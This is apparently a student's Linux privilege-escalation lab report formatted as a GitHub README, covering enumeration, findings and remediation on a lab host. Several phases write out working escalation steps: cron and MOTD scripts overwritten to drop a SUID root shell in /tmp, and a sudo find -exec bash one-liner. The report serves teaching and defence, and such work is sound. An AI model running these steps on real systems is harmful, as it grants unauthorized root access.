<html>
<body>
<!--StartFragment--><html><head></head><body><div><div></div><div><div><p><span>Copy </span><span>and </span><span>paste </span><span>this </span><span>directly </span><span>into </span><span>your </span><span>GitHub </span><code><span>README.md</span></code><span>. </span><span>I’ve </span><span>kept </span><span>the </span><span>screenshot </span><span>links </span><span>in </span><span>the </span><span>original </span><span>HTML </span><code><span>&lt;img </span><span>... </span><span>/&gt;</span></code> <span>format, </span><span>including </span><span>their </span><span>dimensions </span><span>and </span><span>alt </span><span>text.</span></p><div><div><div><div><h1><span>SEC-335 Linux Privilege Escalation Lab</span></h1><h2><span>Vulnerability Discovery, Validation, and Remediation Report</span></h2><blockquote><p><strong><span>Assessment type:</span></strong><span> Authorized educational lab</span><br><strong><span>Scope:</span></strong><span> Local Linux privilege-escalation enumeration and validation</span><br><strong><span>Evidence:</span></strong><span> Terminal screenshots and LinPEAS output</span><br><strong><span>Important:</span></strong><span> Run these tests only on systems you own or are explicitly authorized to assess. Findings below distinguish observed evidence from potential weaknesses where the available screenshots do not conclusively prove exploitation.</span></p></blockquote><div><hr></div><h2><span>1. Executive Summary</span></h2><p><span>This lab assessed a Linux host for local privilege-escalation opportunities. Enumeration combined LinPEAS with manual checks of SUID executables, sudo rules, writable directories and scripts, scheduled root tasks, PATH configuration, login-time MOTD scripts, and a SUID Python executable.</span></p><p><span>The investigation identified several configuration areas that can create privilege-escalation risk when unprivileged users can influence files or commands executed by privileged processes. The walkthrough tested these areas individually and used </span><code><span>hostname</span></code><span> and </span><code><span>id</span></code><span> output to verify the resulting execution context.</span></p><p><span>A finding should be considered </span><strong><span>confirmed</span></strong><span> only when the evidence demonstrates the relevant condition and its impact. A suspicious cron entry, PATH ordering, missing executable, or SUID bit is a lead for investigation—not proof by itself that privilege escalation succeeded.</span></p><h2><span>2. Scope and Lab Environment</span></h2>
Item | Value
-- | --
Target hostname | ws-01
Target IP | 192.168.3.205
SSH port | 10001
Initial user | bthomas
Initial UID | 1004
Enumeration tool | LinPEAS

</div></div></div><div><div><div>Clarify which findings were confirmedMake phase numbering consistent</div></div></div></div></div></div></div></body></html><!--EndFragment-->
</body>
</html>Copy and paste this directly into your GitHub `README.md`. I’ve kept the screenshot links in the original HTML `<img ... />` format, including their dimensions and alt text.

# SEC-335 Linux Privilege Escalation Lab

## Vulnerability Discovery, Validation, and Remediation Report

> **Assessment type:** Authorized educational lab\
> **Scope:** Local Linux privilege-escalation enumeration and validation\
> **Evidence:** Terminal screenshots and LinPEAS output\
> **Important:** Run these tests only on systems you own or are explicitly authorized to assess. Findings below distinguish observed evidence from potential weaknesses where the available screenshots do not conclusively prove exploitation.

---

## 1. Executive Summary

This lab assessed a Linux host for local privilege-escalation opportunities. Enumeration combined LinPEAS with manual checks of SUID executables, sudo rules, writable directories and scripts, scheduled root tasks, PATH configuration, login-time MOTD scripts, and a SUID Python executable.

The investigation identified several configuration areas that can create privilege-escalation risk when unprivileged users can influence files or commands executed by privileged processes. The walkthrough tested these areas individually and used `hostname` and `id` output to verify the resulting execution context.

A finding should be considered **confirmed** only when the evidence demonstrates the relevant condition and its impact. A suspicious cron entry, PATH ordering, missing executable, or SUID bit is a lead for investigation—not proof by itself that privilege escalation succeeded.

## 2. Scope and Lab Environment

| Item             | Value           |
| ---------------- | --------------- |
| Target hostname  | `ws-01`         |
| Target IP        | `192.168.3.205` |
| SSH port         | `10001`         |
| Initial user     | `bthomas`       |
| Initial UID      | `1004`          |
| Enumeration tool | LinPEAS         |

### Objective

Enumerate the target, identify possible local privilege-escalation paths, validate relevant configuration weaknesses in the lab, and document the process with terminal evidence.

### Assessment Coverage

- Initial identity and sudo permission review
- LinPEAS and SUID enumeration
- Writable directories and scripts
- Root-scheduled cron tasks
- Sudo rules involving `find`
- Missing scheduled-task executable
- PATH configuration and command resolution
- MOTD scripts executed during SSH login
- SUID Python executable

---

## 3. Methodology and Evidence

# Phase 0: Preparation and Enumeration

### 0.1 Initial Access and Identity

\<img width="1347" height="565" alt="Initial access, hostname, id, and sudo permissions" src="[https://github.com/user-attachments/assets/0dc7e721-f1f1-4bfc-abf5-7ea4391ecbc9](https://github.com/user-attachments/assets/0dc7e721-f1f1-4bfc-abf5-7ea4391ecbc9)" />

This screenshot shows the target hostname, current user identity, and sudo permissions.

```
hostname
id
sudo -l
```

**Analysis:** `hostname` identifies the target, `id` records the current user and group context, and `sudo -l` shows commands the current account is permitted to run through `sudo`.

### 0.2 Automated Enumeration with LinPEAS

The LinPEAS report was reviewed for configuration issues and potential privilege-escalation leads.

[[View the full LinPEAS output](https://github.com/Christopher-Lavalette/SEC-335/blob/main/LinPEAS-ng_Output_Lavalette.txt)](https://github.com/Christopher-Lavalette/SEC-335/blob/main/LinPEAS-ng_Output_Lavalette.txt)

### 0.3 SUID Enumeration

\<img width="1185" height="872" alt="SUID binary enumeration" src="[https://github.com/user-attachments/assets/8969f83c-4d3c-4617-a1ee-6e83176b2b36](https://github.com/user-attachments/assets/8969f83c-4d3c-4617-a1ee-6e83176b2b36)" />

The SUID search was performed with:

```
find / -perm -4000 -type f 2>/dev/null
```

**Analysis:** This command lists regular files with the set-user-ID (SUID) permission bit. Each result should be checked for ownership, intended purpose, version, and whether its behavior can be influenced by an unprivileged user. The presence of SUID alone does not establish exploitability.

### 0.4 Manual Enumeration

\<img width="1281" height="885" alt="Manual enumeration of SUID files, writable directories, cron jobs, and PATH" src="[https://github.com/user-attachments/assets/20b24f32-6a28-45bc-bd7d-a8ea6dfdb8af](https://github.com/user-attachments/assets/20b24f32-6a28-45bc-bd7d-a8ea6dfdb8af)" />

The following commands examined SUID binaries, directory permissions, cron configurations, and the PATH environment variable:

```
find / -perm -4000 -type f 2>/dev/null
ls -ld /opt/lab/bin
ls -la /opt/lab/bin
ls -ld /opt/lab/scripts
ls -la /opt/lab/scripts
ls -ld /etc/update-motd.d
cat /etc/cron.d/lab-backup
cat /etc/cron.d/lab-rotate
cat /etc/cron.d/lab-agent
echo "$PATH"
```

\<img width="1184" height="610" alt="Additional enumeration of PATH configuration, scripts, and tools" src="[https://github.com/user-attachments/assets/2e65567b-4d52-4668-9e7c-fd249dc77527](https://github.com/user-attachments/assets/2e65567b-4d52-4668-9e7c-fd249dc77527)" />

Additional checks examined the PATH configuration, executable permissions, script contents, and available tools:

```
cat /etc/profile.d/lab-path.sh
ls -l /opt/lab/bin/agent
ls -l /opt/lab/bin/python3
cat /opt/lab/bin/backup.sh
cat /opt/lab/scripts/rotate.sh
ls -la /opt/lab/tools
```

**Analysis:** The goal was to determine which files are executed by privileged tasks, who can modify those files or their parent directories, whether scheduled tasks use absolute command paths, and whether the current PATH includes directories that may be writable by an unprivileged account.

---

# Phase 1: Writable Directory and Root Cron Job

### 1.1 Discovery

\<img width="926" height="380" alt="Backup cron configuration and script permissions" src="[https://github.com/user-attachments/assets/5e40714a-f135-48d0-af8c-3f10b56939a9](https://github.com/user-attachments/assets/5e40714a-f135-48d0-af8c-3f10b56939a9)" />

The following commands inspected the backup cron job, directory permissions, and original script:

```
cat /etc/cron.d/lab-backup
ls -ld /opt/lab/bin
cat /opt/lab/bin/backup.sh
```

The script was scheduled to run as root, making its permissions important to the investigation.

### 1.2 Script Modification

The following script was used during the test:

```
cat > /opt/lab/bin/backup.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chmod u+s /tmp/rootshell
echo "[V1] Backup cron payload executed"
EOF

chmod +x /opt/lab/bin/backup.sh
cat /opt/lab/bin/backup.sh
```

\<img width="1649" height="677" alt="Backup script modification before waiting for cron execution" src="[https://github.com/user-attachments/assets/2d3d4d5c-65b2-4f9f-81a4-2832517fc7e7](https://github.com/user-attachments/assets/2d3d4d5c-65b2-4f9f-81a4-2832517fc7e7)" />

The shorter script-writing commands were also entered:

```
echo '#!/bin/bash' > /opt/lab/bin/backup.sh
echo 'cp /bin/bash /tmp/rootshell; chmod u+s /tmp/rootshell' >> /opt/lab/bin/backup.sh
```

### 1.3 Verification

\<img width="1596" height="828" alt="V1 verification showing network listeners, hostname, and root effective identity" src="[https://github.com/user-attachments/assets/8e15f197-a5ca-4d21-9849-7f43dcbe1702](https://github.com/user-attachments/assets/8e15f197-a5ca-4d21-9849-7f43dcbe1702)" />

After waiting for the scheduled task, the resulting shell was tested. The screenshot documents the observed identity and provides evidence for determining whether root effective privileges were obtained.

**Root cause:** A privileged scheduled task can be compromised if an unprivileged user can modify a script that the task executes.

**Recommended remediation:** Make the script and every parent directory writable only by trusted administrators. Use root-owned files, restrictive permissions, and absolute paths for commands invoked by scheduled tasks.

---

# Phase 2: Sudo `NOPASSWD` Wildcard Using `find`

\<img width="1306" height="588" alt="Sudo find command and root identity verification" src="[https://github.com/user-attachments/assets/867eb97b-2bf3-45ac-86fb-ab6dadb38e4b](https://github.com/user-attachments/assets/867eb97b-2bf3-45ac-86fb-ab6dadb38e4b)" />

The following command tested the sudo rule involving `find`:

```
sudo find /opt/lab/tools/ -exec /bin/bash -p \;
```

The `hostname` and `id` commands were then used to verify the target and resulting identity:

```
hostname
id
```

**Analysis:** Some programs permitted through `sudo` can launch other commands. A rule allowing a user to run `find` as root may therefore grant more capability than intended, especially if arguments are insufficiently restricted.

**Root cause:** An overly broad sudoers rule allows a utility with command-execution functionality to run with elevated privileges.

**Recommended remediation:** Remove the broad rule or replace it with a narrowly scoped administrative mechanism. Avoid wildcard argument restrictions for commands that can spawn shells or execute arbitrary programs. Validate the effective policy with `sudo -l`.

---

# Phase 3: World-Writable Cron Script

### 3.1 Script Modification

\<img width="1590" height="590" alt="V3 rotation script modification before waiting for cron execution" src="[https://github.com/user-attachments/assets/9bdfc31e-f4fd-4f2f-9091-cbd9398c0aaa](https://github.com/user-attachments/assets/9bdfc31e-f4fd-4f2f-9091-cbd9398c0aaa)" />

The rotation script was modified during the test:

```
echo '#!/bin/bash' > /opt/lab/scripts/rotate.sh
echo 'cp /bin/bash /tmp/rootshell; chmod u+s /tmp/rootshell' >> /opt/lab/scripts/rotate.sh
```

### 3.2 Verification

\<img width="1601" height="779" alt="V3 post-wait privilege-escalation verification" src="[https://github.com/user-attachments/assets/74d110b5-e5d7-4267-84f0-b75a2f8d69ce](https://github.com/user-attachments/assets/74d110b5-e5d7-4267-84f0-b75a2f8d69ce)" />

This screenshot documents the observed result after waiting for the scheduled task.

**Analysis:** If a root-scheduled job executes a script writable by an unprivileged account, edits to that script may execute with the task's privileges. Confirm both the cron configuration and the permissions on the script and all parent directories.

**Root cause:** The scheduled task trusts a script whose integrity is not protected from unprivileged modification.

**Recommended remediation:** Ensure privileged scripts are owned by root and are not writable by group or other users. Review parent-directory permissions and monitor changes to scheduled-task scripts.

---

# Phase 4: Missing Agent Binary

### 4.1 Initial Investigation

\<img width="1607" height="511" alt="V4 missing agent binary investigation and preparation" src="[https://github.com/user-attachments/assets/d6e06841-4324-422e-af68-50bc2de31645](https://github.com/user-attachments/assets/d6e06841-4324-422e-af68-50bc2de31645)" />

Enumeration identified a root-scheduled task referencing `/opt/lab/bin/agent`, which was initially absent.

### 4.2 Post-Wait Verification

\<img width="1662" height="650" alt="V4 post-wait verification of the agent binary vector" src="[https://github.com/user-attachments/assets/ff0de7dd-1c0f-46b0-bb84-2b1f4ed7f612](https://github.com/user-attachments/assets/ff0de7dd-1c0f-46b0-bb84-2b1f4ed7f612)" />

This screenshot documents the observed result after the scheduled task had time to run.

**Analysis:** A missing executable referenced by a privileged task can create risk if an unprivileged user can create a file at that path or modify a parent directory. The missing file alone is not enough to prove a vulnerability; permissions and task behavior must also be established.

**Root cause:** A privileged task may trust an executable path without ensuring that the executable exists and is protected from unauthorized creation or replacement.

**Recommended remediation:** Install required executables at administrator-controlled paths, make the executable and its parent directories root-owned and non-writable by unprivileged users, and alert on missing binaries used by privileged tasks.

---

# Phase 5: PATH Hijacking

\<img width="1252" height="780" alt="V5 PATH hijacking investigation and testing" src="[https://github.com/user-attachments/assets/5b7a5fb8-9bf9-434b-902a-f8a92b61a81b](https://github.com/user-attachments/assets/5b7a5fb8-9bf9-434b-902a-f8a92b61a81b)" />

The investigation examined the PATH configuration, which placed `/opt/lab/bin` first.

**Analysis:** When a privileged script invokes a command by name rather than by absolute path, the shell searches PATH directories in order. If an unprivileged user can write to an earlier directory, a malicious executable with the expected command name may be selected instead of the intended system binary.

The PATH order alone does not confirm exploitability; directory permissions and the privileged script's command usage must also be verified.

**Root cause:** A privileged process may resolve commands through an environment that includes directories not controlled by administrators.

**Recommended remediation:** Use absolute paths for commands in privileged scripts, assign a safe and explicit PATH within the script or service configuration, and ensure every directory in that PATH is trusted and not writable by unprivileged users.

---

# Phase 6: World-Writable MOTD Directory

### 6.1 Script Preparation

\<img width="1524" height="543" alt="V6 MOTD payload preparation before disconnecting" src="[https://github.com/user-attachments/assets/ff69ccbf-babc-47a6-a247-45f326e1f32b](https://github.com/user-attachments/assets/ff69ccbf-babc-47a6-a247-45f326e1f32b)" />

The following script was prepared to test execution during a subsequent SSH login:

```
cat > /etc/update-motd.d/99-lab-pwn <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chmod u+s /tmp/rootshell
echo "[V6] MOTD payload executed"
EOF

chmod +x /etc/update-motd.d/99-lab-pwn
cat /etc/update-motd.d/99-lab-pwn
```

The SSH session was disconnected and re-established to test login behavior.

### 6.2 Login Verification

\<img width="922" height="839" alt="V6 MOTD payload executed during SSH login" src="[https://github.com/user-attachments/assets/4d4e6568-e32f-4a3a-877c-6bcbab1b0b30](https://github.com/user-attachments/assets/4d4e6568-e32f-4a3a-877c-6bcbab1b0b30)" />

The login output contains the marker:

```
[V6] MOTD payload executed
```

\<img width="971" height="437" alt="V6 root effective identity and target hostname verification" src="[https://github.com/user-attachments/assets/51443d7e-deef-4ea7-b57f-d4eec3ec55dd](https://github.com/user-attachments/assets/51443d7e-deef-4ea7-b57f-d4eec3ec55dd)" />

The verification output shows the hostname and `euid=0(root)`. The real UID remained `bthomas`, while the effective UID was root.

**Analysis:** On systems configured to execute MOTD scripts during login, a script in the MOTD directory may run as part of the login process. If that directory or a script within it is writable by an unprivileged user, it may permit code execution in the context of the process invoking it. The precise execution context depends on the system's PAM/SSH configuration.

**Root cause:** Login-time scripts were not sufficiently protected from unauthorized modification.

**Recommended remediation:** Restrict ownership and write permissions on `/etc/update-motd.d` and its contents to trusted administrators. Review SSH/PAM MOTD configuration and audit changes to login-time scripts.

---

# Phase 7: SUID Python

\<img width="1452" height="922" alt="V7 SUID Python one-line test" src="[https://github.com/user-attachments/assets/42dd7662-36b2-440d-81f8-ac826d8ebaf7](https://github.com/user-attachments/assets/42dd7662-36b2-440d-81f8-ac826d8ebaf7)" />

The SUID Python executable identified during enumeration was tested as a potential privilege-escalation vector. The one-liner shown in the screenshot attempted to change the process identity to root and launch a privileged shell.

The identity and hostname were checked with:

```
hostname
id
```

Successful execution of both identity changes should show `uid=0(root)` and `gid=0(root)`. The actual command output determines whether the test succeeded. Distinguish the real UID (`uid`) from the effective UID (`euid`); do not report success solely because the Python executable has an SUID bit.

**Analysis:** An interpreter with SUID permissions can be especially dangerous because interpreters can execute arbitrary code. However, operating-system behavior and interpreter protections can affect whether SUID privileges are retained. The screenshot's command output is the evidence needed to determine the outcome.

**Root cause:** A general-purpose interpreter was configured with elevated execution permissions, potentially allowing untrusted code to run with those privileges.

**Recommended remediation:** Remove unnecessary SUID permissions from interpreters and other general-purpose executables. Use narrowly scoped privileged helpers instead, and regularly audit SUID files for unexpected entries.

---

## 4. Consolidated Findings

| Finding                                 | Security impact                                      | Evidence needed for confirmation                                                        | Recommended priority                       |
| --------------------------------------- | ---------------------------------------------------- | --------------------------------------------------------------------------------------- | ------------------------------------------ |
| Writable root-scheduled backup script   | Potential execution as root                          | Root-owned cron configuration, writable script/path, and verified identity output       | Critical if root execution is confirmed    |
| Broad sudo permission for `find`        | Potential root shell or arbitrary command execution  | `sudo -l` rule and successful identity verification                                     | Critical if root execution is confirmed    |
| Writable root-scheduled rotation script | Potential execution as root                          | Cron entry, file/directory permissions, and verified task result                        | Critical if root execution is confirmed    |
| Missing agent executable                | Possible executable-path substitution                | Task definition, permissions on path and parent directories, and observed task behavior | High if substitution is possible           |
| Untrusted directory early in PATH       | Possible command substitution by a privileged script | PATH, directory permissions, and script command resolution                              | High if privileged resolution is confirmed |
| Writable MOTD script location           | Potential privileged code execution during login     | Directory/script permissions, login execution evidence, and identity output             | Critical if root execution is confirmed    |
| SUID Python interpreter                 | Potential privileged code execution                  | SUID ownership/mode and verified real/effective identity                                | High if exploitability is confirmed        |

> **Severity note:** These priorities are conditional, based on potential impact. Final severity should reflect verified exploitability, actual permissions, and the lab's scoring criteria.

---

## 5. Recommendations

1. **Harden privileged scripts.** Ensure root-scheduled scripts and their parent directories are owned by root and cannot be modified by unprivileged users.
2. **Review cron configuration.** Audit entries under `/etc/cron.d` and related scheduler locations. Use absolute executable paths and restrict who can alter task definitions and their dependencies.
3. **Reduce sudo permissions.** Remove broad rules for utilities that can spawn shells or execute other programs. Grant only the minimum required command and argument set.
4. **Secure executable paths.** Use an explicit, trusted PATH for privileged tasks and absolute paths for critical commands. Do not include user-writable directories in privileged command resolution.
5. **Protect MOTD and login scripts.** Restrict write access to `/etc/update-motd.d` and related login hooks; monitor for unauthorized changes.
6. **Audit SUID binaries.** Remove unnecessary SUID bits, especially from interpreters and general-purpose tools, and review the remaining files regularly.
7. **Monitor integrity changes.** Use file-integrity monitoring or configuration management to detect changes to cron scripts, privileged executables, sudoers files, and login-time scripts.
8. **Retest after remediation.** Repeat the relevant enumeration and verification steps to confirm that each attack path is closed.

---

## 6. Conclusion

The lab combined automated enumeration with manual inspection to investigate potential Linux privilege-escalation paths. The tests covered cron jobs, sudo permissions, writable directories, PATH configuration, MOTD scripts, and a SUID Python executable.

The [[LinPEAS report](https://github.com/Christopher-Lavalette/SEC-335/blob/main/LinPEAS-ng_Output_Lavalette.txt)](https://github.com/Christopher-Lavalette/SEC-335/blob/main/LinPEAS-ng_Output_Lavalette.txt) and terminal screenshots document the investigation. Each vector should be reported according to the results actually shown by the evidence, distinguishing a potential vulnerability from a verified privilege escalation.

---

## Appendix A — Evidence Index

| Phase                            | Evidence                                                                                      |
| -------------------------------- | --------------------------------------------------------------------------------------------- |
| 0 — Initial identity and sudo    | [[Screenshot](https://github.com/user-attachments/assets/0dc7e721-f1f1-4bfc-abf5-7ea4391ecbc9)](https://github.com/user-attachments/assets/0dc7e721-f1f1-4bfc-abf5-7ea4391ecbc9) |
| 0 — SUID enumeration             | [[Screenshot](https://github.com/user-attachments/assets/8969f83c-4d3c-4617-a1ee-6e83176b2b36)](https://github.com/user-attachments/assets/8969f83c-4d3c-4617-a1ee-6e83176b2b36) |
| 0 — Manual enumeration           | [[Screenshot](https://github.com/user-attachments/assets/20b24f32-6a28-45bc-bd7d-a8ea6dfdb8af)](https://github.com/user-attachments/assets/20b24f32-6a28-45bc-bd7d-a8ea6dfdb8af) |
| 0 — PATH and script checks       | [[Screenshot](https://github.com/user-attachments/assets/2e65567b-4d52-4668-9e7c-fd249dc77527)](https://github.com/user-attachments/assets/2e65567b-4d52-4668-9e7c-fd249dc77527) |
| 1 — Backup cron discovery        | [[Screenshot](https://github.com/user-attachments/assets/5e40714a-f135-48d0-af8c-3f10b56939a9)](https://github.com/user-attachments/assets/5e40714a-f135-48d0-af8c-3f10b56939a9) |
| 1 — Backup script modification   | [[Screenshot](https://github.com/user-attachments/assets/2d3d4d5c-65b2-4f9f-81a4-2832517fc7e7)](https://github.com/user-attachments/assets/2d3d4d5c-65b2-4f9f-81a4-2832517fc7e7) |
| 1 — Verification                 | [[Screenshot](https://github.com/user-attachments/assets/8e15f197-a5ca-4d21-9849-7f43dcbe1702)](https://github.com/user-attachments/assets/8e15f197-a5ca-4d21-9849-7f43dcbe1702) |
| 2 — Sudo `find` test             | [[Screenshot](https://github.com/user-attachments/assets/867eb97b-2bf3-45ac-86fb-ab6dadb38e4b)](https://github.com/user-attachments/assets/867eb97b-2bf3-45ac-86fb-ab6dadb38e4b) |
| 3 — Rotation script modification | [[Screenshot](https://github.com/user-attachments/assets/9bdfc31e-f4fd-4f2f-9091-cbd9398c0aaa)](https://github.com/user-attachments/assets/9bdfc31e-f4fd-4f2f-9091-cbd9398c0aaa) |
| 3 — Verification                 | [[Screenshot](https://github.com/user-attachments/assets/74d110b5-e5d7-4267-84f0-b75a2f8d69ce)](https://github.com/user-attachments/assets/74d110b5-e5d7-4267-84f0-b75a2f8d69ce) |
| 4 — Missing agent investigation  | [[Screenshot](https://github.com/user-attachments/assets/d6e06841-4324-422e-af68-50bc2de31645)](https://github.com/user-attachments/assets/d6e06841-4324-422e-af68-50bc2de31645) |
| 4 — Post-wait verification       | [[Screenshot](https://github.com/user-attachments/assets/ff0de7dd-1c0f-46b0-bb84-2b1f4ed7f612)](https://github.com/user-attachments/assets/ff0de7dd-1c0f-46b0-bb84-2b1f4ed7f612) |
| 5 — PATH hijacking               | [[Screenshot](https://github.com/user-attachments/assets/5b7a5fb8-9bf9-434b-902a-f8a92b61a81b)](https://github.com/user-attachments/assets/5b7a5fb8-9bf9-434b-902a-f8a92b61a81b) |
| 6 — MOTD script preparation      | [[Screenshot](https://github.com/user-attachments/assets/ff69ccbf-babc-47a6-a247-45f326e1f32b)](https://github.com/user-attachments/assets/ff69ccbf-babc-47a6-a247-45f326e1f32b) |
| 6 — Login marker                 | [[Screenshot](https://github.com/user-attachments/assets/4d4e6568-e32f-4a3a-877c-6bcbab1b0b30)](https://github.com/user-attachments/assets/4d4e6568-e32f-4a3a-877c-6bcbab1b0b30) |
| 6 — Identity verification        | [[Screenshot](https://github.com/user-attachments/assets/51443d7e-deef-4ea7-b57f-d4eec3ec55dd)](https://github.com/user-attachments/assets/51443d7e-deef-4ea7-b57f-d4eec3ec55dd) |
| 7 — SUID Python test             | [[Screenshot](https://github.com/user-attachments/assets/42dd7662-36b2-440d-81f8-ac826d8ebaf7)](https://github.com/user-attachments/assets/42dd7662-36b2-440d-81f8-ac826d8ebaf7) |

Clarify which findings were confirmedMake phase numbering consistent